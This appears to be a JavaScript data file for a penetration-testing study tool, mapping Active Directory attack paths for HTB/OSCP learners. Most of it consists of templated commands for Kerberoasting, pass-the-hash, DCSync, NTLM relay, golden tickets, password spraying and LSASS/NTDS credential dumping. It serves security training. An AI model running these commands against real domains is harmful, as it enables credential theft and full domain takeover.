// ============================================================
// NullPath Domain — Active Directory (Reference Implementation)
// ============================================================

import { DomainId, AttackPhase, Difficulty, HTBFrequency } from '../schema.js';

export const domainData = {
  id: DomainId.ACTIVE_DIRECTORY,
  name: 'Active Directory',
  tagline: 'From domain user to Domain Admin — every path mapped.',

  // ── Overview ──
  overview: {
    description: `Active Directory (AD) is the identity and access management backbone of 95% of enterprise Windows environments. It manages users, computers, groups, and permissions through LDAP, Kerberos, and DNS. For attackers, AD is the crown jewel — compromising the domain controller means owning every machine and user account in the organization.`,
    whyItMatters: [
      'Present in virtually every corporate network and most HTB/OSCP scenarios',
      'Domain Admin access = full control of every machine, user, and resource',
      'Rich attack surface: Kerberos, LDAP, DNS, SMB, NTLM, certificate services',
      'Attack chains can be complex (user → service account → delegation → DA)',
      'BloodHound has made AD attack path discovery semi-automated',
    ],
    prerequisites: [
      'Basic Windows networking (SMB, RPC, DNS)',
      'Understanding of authentication (NTLM vs Kerberos)',
      'Familiarity with LDAP queries',
      'PowerShell basics',
    ],
    osFrequency: { htb: HTBFrequency.COMMON, oscp: HTBFrequency.COMMON, realWorld: HTBFrequency.COMMON },
  },

  // ── Attack Surface Map ──
  attackSurface: {
    entryPoints: [
      { name: 'LDAP (389/636)', description: 'Directory queries, user/group enum, object attribute extraction', phase: AttackPhase.RECON },
      { name: 'Kerberos (88)', description: 'Ticket requests, AS-REP/Kerberoasting, user enum via error codes', phase: AttackPhase.RECON },
      { name: 'SMB (445)', description: 'Share access, null sessions, relay attacks, lateral movement', phase: AttackPhase.RECON },
      { name: 'DNS (53)', description: 'Domain discovery, zone transfers, record enumeration', phase: AttackPhase.RECON },
      { name: 'RPC (135)', description: 'User/group enumeration, password policy extraction', phase: AttackPhase.RECON },
      { name: 'WinRM (5985/5986)', description: 'Remote PowerShell execution with valid credentials', phase: AttackPhase.FOOTHOLD },
      { name: 'ADCS (HTTP)', description: 'Certificate template abuse (ESC1-ESC8)', phase: AttackPhase.PRIVESC },
    ],
    commonMisconfigurations: [
      'Unconstrained delegation on computer accounts',
      'SPN accounts with weak passwords (Kerberoastable)',
      'Pre-auth disabled accounts (AS-REP Roastable)',
      'Excessive ACL permissions (GenericAll, WriteDACL)',
      'Certificate template misconfigurations (ESC1-ESC8)',
      'SMB signing disabled on non-DC machines',
      'LAPS not deployed (same local admin password everywhere)',
    ],
  },

  // ── Techniques ──
  techniques: [
    {
      id: 'ad-enum',
      name: 'Domain Enumeration',
      phase: AttackPhase.RECON,
      difficulty: Difficulty.BEGINNER,
      description: 'Gather domain structure, users, groups, computers, trusts, and policies. The foundation for all AD attacks.',
      steps: [
        { command: 'crackmapexec smb {dc_ip} -u "" -p "" --shares', description: 'Null session share enum' },
        { command: 'ldapsearch -x -H ldap://{dc_ip} -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName', description: 'LDAP user enum' },
        { command: 'kerbrute userenum -d {domain} --dc {dc_ip} users.txt', description: 'Kerberos user enum (no creds needed)' },
        { command: 'bloodhound-python -u {user} -p {pass} -d {domain} -dc {dc_ip} -c All', description: 'Full BloodHound collection' },
        { command: 'crackmapexec smb {dc_ip} -u {user} -p {pass} --users', description: 'Authenticated user enum' },
        { command: 'crackmapexec smb {dc_ip} -u {user} -p {pass} --pass-pol', description: 'Password policy' },
      ],
      tools: ['crackmapexec', 'bloodhound', 'ldapsearch', 'kerbrute', 'enum4linux-ng'],
      relatedFindings: ['null-session', 'user-enumeration', 'password-policy-weak'],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'kerberoasting',
      name: 'Kerberoasting',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'Request TGS tickets for service accounts (SPN-registered), then crack them offline. Any domain user can do this.',
      steps: [
        { command: 'impacket-GetUserSPNs {domain}/{user}:{pass} -dc-ip {dc_ip} -request', description: 'Request all service tickets' },
        { command: 'hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt', description: 'Crack TGS hashes (mode 13100)' },
        { command: 'john --format=krb5tgs hashes.txt --wordlist=rockyou.txt', description: 'Alternative: John the Ripper' },
      ],
      indicators: [
        'Service accounts with SPNs visible in BloodHound',
        'Accounts with old password last-set dates',
        'Non-MSA service accounts in privileged groups',
      ],
      tools: ['impacket-getnpusers', 'hashcat', 'john', 'rubeus'],
      relatedFindings: ['kerberoasting', 'weak-password'],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'asrep-roasting',
      name: 'AS-REP Roasting',
      phase: AttackPhase.FOOTHOLD,
      difficulty: Difficulty.BEGINNER,
      description: 'Target accounts with Kerberos pre-auth disabled. Request AS-REP and crack offline. Works without any credentials.',
      steps: [
        { command: 'impacket-GetNPUsers {domain}/ -usersfile users.txt -dc-ip {dc_ip} -format hashcat', description: 'Request AS-REP for users without pre-auth' },
        { command: 'impacket-GetNPUsers {domain}/{user}:{pass} -dc-ip {dc_ip} -request', description: 'With creds: auto-find roastable accounts' },
        { command: 'hashcat -m 18200 hashes.txt rockyou.txt', description: 'Crack AS-REP (mode 18200)' },
      ],
      indicators: [
        'Accounts with DONT_REQUIRE_PREAUTH flag',
        'BloodHound shows "AS-REP Roastable" accounts',
      ],
      tools: ['impacket-getnpusers', 'hashcat', 'john', 'kerbrute'],
      relatedFindings: ['as-rep-roasting', 'weak-password'],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'pass-the-hash',
      name: 'Pass-the-Hash (PtH)',
      phase: AttackPhase.LATERAL,
      difficulty: Difficulty.BEGINNER,
      description: 'Authenticate using NTLM hash instead of plaintext password. No cracking required.',
      steps: [
        { command: 'crackmapexec smb {target} -u {user} -H {ntlm_hash}', description: 'Validate hash works' },
        { command: 'impacket-psexec {domain}/{user}@{target} -hashes :{ntlm_hash}', description: 'Get SYSTEM shell via PsExec' },
        { command: 'impacket-wmiexec {domain}/{user}@{target} -hashes :{ntlm_hash}', description: 'Stealthier exec via WMI' },
        { command: 'evil-winrm -i {target} -u {user} -H {ntlm_hash}', description: 'WinRM shell with hash' },
      ],
      indicators: [
        'NTLM hash obtained from SAM/NTDS dump, Mimikatz, or other credential theft',
        'Target service accepts NTLM authentication',
      ],
      tools: ['crackmapexec', 'impacket-psexec', 'impacket-wmiexec', 'evil-winrm', 'mimikatz'],
      relatedFindings: ['smb-signing-disabled'],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'dcsync',
      name: 'DCSync',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'Replicate domain credentials from a DC using the Directory Replication Service (DRS) protocol. Requires Replicating Directory Changes privileges.',
      steps: [
        { command: 'impacket-secretsdump {domain}/{user}:{pass}@{dc_ip}', description: 'Dump all domain hashes' },
        { command: 'impacket-secretsdump {domain}/{user}@{dc_ip} -hashes :{hash}', description: 'DCSync with hash auth' },
        { command: 'mimikatz "lsadump::dcsync /domain:{domain} /user:Administrator"', description: 'DCSync specific user' },
      ],
      indicators: [
        'User/group has Replicating Directory Changes + Replicating Directory Changes All',
        'BloodHound path to DCSync privileges',
      ],
      tools: ['impacket-secretsdump', 'mimikatz'],
      relatedFindings: ['delegation-abuse'],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'ntlm-relay',
      name: 'NTLM Relay',
      phase: AttackPhase.LATERAL,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'Intercept NTLM authentication and relay it to another service. Devastating when SMB signing is disabled.',
      steps: [
        { command: 'impacket-ntlmrelayx -tf targets.txt -smb2support', description: 'Set up relay (SAM dump on success)' },
        { command: 'impacket-ntlmrelayx -tf targets.txt -smb2support -e shell.exe', description: 'Relay + execute payload' },
        { command: 'impacket-ntlmrelayx -t ldap://{dc_ip} --delegate-access', description: 'Relay to LDAP for RBCD' },
        { command: 'responder -I eth0 -dwP', description: 'Capture NTLM hashes (combine with relay)' },
      ],
      indicators: [
        'SMB signing disabled on target (nmap --script smb2-security-mode)',
        'LLMNR/NBT-NS/mDNS enabled in network',
      ],
      tools: ['crackmapexec', 'impacket-psexec'],
      relatedFindings: ['smb-signing-disabled', 'ntlm-auth-exposed'],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'constrained-delegation',
      name: 'Delegation Abuse',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.ADVANCED,
      description: 'Abuse Kerberos delegation (unconstrained, constrained, RBCD) to impersonate privileged users.',
      steps: [
        { command: 'impacket-findDelegation {domain}/{user}:{pass} -dc-ip {dc_ip}', description: 'Find delegation configurations' },
        { command: 'impacket-getST -spn cifs/{target} -impersonate Administrator {domain}/{service_user}:{pass}', description: 'Constrained delegation: get ticket as Admin' },
        { command: 'export KRB5CCNAME=Administrator.ccache', description: 'Use the impersonated ticket' },
        { command: 'impacket-psexec -k -no-pass {domain}/Administrator@{target}', description: 'Authenticate with the ticket' },
      ],
      indicators: [
        'BloodHound: "Allowed to Delegate" edges',
        'msDS-AllowedToDelegateTo attribute set on accounts',
        'Unconstrained delegation on non-DC computers',
      ],
      tools: ['bloodhound', 'rubeus', 'impacket-psexec'],
      relatedFindings: ['delegation-abuse'],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'adcs-abuse',
      name: 'ADCS Certificate Abuse (ESC1-ESC8)',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.ADVANCED,
      description: 'Abuse misconfigured Active Directory Certificate Services templates to escalate privileges to Domain Admin.',
      steps: [
        { command: 'certipy find -u {user}@{domain} -p {pass} -dc-ip {dc_ip} -vulnerable', description: 'Find vulnerable templates' },
        { command: 'certipy req -u {user}@{domain} -p {pass} -ca {ca_name} -template {vuln_template} -upn Administrator@{domain}', description: 'ESC1: Request cert as Admin' },
        { command: 'certipy auth -pfx administrator.pfx -dc-ip {dc_ip}', description: 'Authenticate with the cert → get NT hash' },
      ],
      indicators: [
        'Certificate templates with enrollee supplies subject name (ESC1)',
        'Templates allowing low-privilege enrollment with EKU for client auth',
        'certipy or Certify output shows VULNERABLE templates',
      ],
      tools: ['bloodhound'],
      relatedFindings: ['delegation-abuse'],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'golden-ticket',
      name: 'Golden Ticket',
      phase: AttackPhase.PERSISTENCE,
      difficulty: Difficulty.ADVANCED,
      description: 'Forge a TGT using the KRBTGT hash. Provides unlimited domain access until the KRBTGT password is rotated twice.',
      steps: [
        { command: 'impacket-secretsdump {domain}/{admin}:{pass}@{dc_ip}', description: 'Get KRBTGT hash via DCSync' },
        { command: 'impacket-ticketer -domain {domain} -domain-sid {sid} -nthash {krbtgt_hash} Administrator', description: 'Forge golden ticket' },
        { command: 'export KRB5CCNAME=Administrator.ccache', description: 'Use the forged ticket' },
        { command: 'impacket-psexec -k -no-pass {domain}/Administrator@{dc_host}', description: 'Access DC with golden ticket' },
      ],
      indicators: [
        'KRBTGT hash obtained (requires domain admin or DCSync)',
        'Used for persistence after initial domain compromise',
      ],
      tools: ['impacket-secretsdump', 'mimikatz', 'rubeus'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.RARE,
    },
    {
      id: 'password-spray',
      name: 'Password Spraying',
      phase: AttackPhase.FOOTHOLD,
      difficulty: Difficulty.BEGINNER,
      description: 'Try common passwords against all domain users. Low and slow to avoid lockout.',
      steps: [
        { command: 'crackmapexec smb {dc_ip} -u users.txt -p "Winter2024!" --no-brute', description: 'Spray one password against all users' },
        { command: 'kerbrute passwordspray -d {domain} --dc {dc_ip} users.txt "Company2024!"', description: 'Kerberos-based spray (stealthier)' },
      ],
      indicators: [
        'Large user list obtained from enum',
        'Weak password policy (no lockout or high threshold)',
        'Seasonal/company-based passwords common in enterprise',
      ],
      tools: ['crackmapexec', 'kerbrute', 'hydra'],
      relatedFindings: ['password-policy-weak', 'weak-password'],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'acl-abuse',
      name: 'ACL / Permission Abuse',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'Abuse excessive Active Directory permissions (GenericAll, WriteDACL, GenericWrite, etc.) to escalate privileges.',
      steps: [
        { command: 'bloodhound-python -u {user} -p {pass} -d {domain} -dc {dc_ip} -c All', description: 'Collect ACL data for BloodHound' },
        { command: 'net rpc password {target_user} "NewP@ss123!" -U {domain}/{user}%{pass} -S {dc_ip}', description: 'GenericAll on user: reset password' },
        { command: 'impacket-dacledit -action write -rights DCSync -principal {user} -target-dn "DC=domain,DC=local" {domain}/{user}:{pass}', description: 'WriteDACL: grant yourself DCSync' },
      ],
      indicators: [
        'BloodHound shortest path shows ACL edges',
        'GenericAll, GenericWrite, WriteDACL, WriteOwner on objects',
        'Nested group memberships granting unexpected permissions',
      ],
      tools: ['bloodhound', 'powerview'],
      relatedFindings: ['delegation-abuse'],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'credential-theft',
      name: 'Credential Theft (SAM/LSASS/NTDS)',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'Extract credentials from local SAM database, LSASS memory, or the domain NTDS.dit database.',
      steps: [
        { command: 'impacket-secretsdump {domain}/{user}:{pass}@{target} -just-dc-ntlm', description: 'DCSync: NTDS hashes only' },
        { command: 'crackmapexec smb {target} -u {admin} -p {pass} --sam', description: 'Dump local SAM database' },
        { command: 'crackmapexec smb {target} -u {admin} -p {pass} --lsa', description: 'Dump LSA secrets' },
        { command: 'crackmapexec smb {target} -u {admin} -p {pass} -M lsassy', description: 'Dump LSASS remotely' },
      ],
      indicators: [
        'Local admin access on target',
        'Domain Admin for NTDS dump',
        'Credentials in memory from logged-in sessions',
      ],
      tools: ['impacket-secretsdump', 'crackmapexec', 'mimikatz'],
      relatedFindings: ['data-exposure'],
      htbFrequency: HTBFrequency.COMMON,
    },
  ],

  // ── Decision Tree ──
  decisionTree: {
    root: 'Do you have domain credentials?',
    nodes: [
      {
        id: 'no-creds',
        question: 'No credentials yet',
        children: [
          { label: 'Try null sessions', technique: 'ad-enum' },
          { label: 'Enumerate users via Kerberos', technique: 'ad-enum' },
          { label: 'AS-REP Roast (no creds needed)', technique: 'asrep-roasting' },
          { label: 'Password spray', technique: 'password-spray' },
          { label: 'NTLM relay / Responder', technique: 'ntlm-relay' },
        ],
      },
      {
        id: 'user-creds',
        question: 'Have domain user credentials',
        children: [
          { label: 'Run BloodHound', technique: 'ad-enum' },
          { label: 'Kerberoast service accounts', technique: 'kerberoasting' },
          { label: 'Check ACL abuse paths', technique: 'acl-abuse' },
          { label: 'Check ADCS templates', technique: 'adcs-abuse' },
          { label: 'Check delegation settings', technique: 'constrained-delegation' },
          { label: 'Spray more passwords', technique: 'password-spray' },
        ],
      },
      {
        id: 'admin-creds',
        question: 'Have local admin on a machine',
        children: [
          { label: 'Dump SAM/LSA/LSASS', technique: 'credential-theft' },
          { label: 'Pass-the-Hash to other machines', technique: 'pass-the-hash' },
          { label: 'Check for domain admin sessions', technique: 'credential-theft' },
        ],
      },
      {
        id: 'domain-admin',
        question: 'Have Domain Admin',
        children: [
          { label: 'DCSync all hashes', technique: 'dcsync' },
          { label: 'Golden Ticket for persistence', technique: 'golden-ticket' },
        ],
      },
    ],
  },

  // ── Tools Used ──
  tools: ['bloodhound', 'crackmapexec', 'impacket-secretsdump', 'impacket-psexec', 'impacket-wmiexec', 'impacket-getnpusers', 'kerbrute', 'rubeus', 'mimikatz', 'evil-winrm', 'ldapsearch', 'powerview'],

  // ── Related Technologies ──
  relatedTechnologies: ['active-directory', 'kerberos', 'ldap', 'smb', 'dns', 'winrm'],

  // ── See Also ──
  seeAlso: {
    domains: ['windows-privesc', 'tunneling-pivoting'],
    externalLinks: [
      { name: 'HackTricks — Active Directory', url: 'https://book.hacktricks.xyz/windows-hardening/active-directory-methodology' },
      { name: 'The Hacker Recipes — AD', url: 'https://www.thehacker.recipes/ad/' },
      { name: 'ired.team — AD', url: 'https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse' },
      { name: 'MITRE ATT&CK — Enterprise', url: 'https://attack.mitre.org/matrices/enterprise/' },
    ],
  },
};

export default domainData;
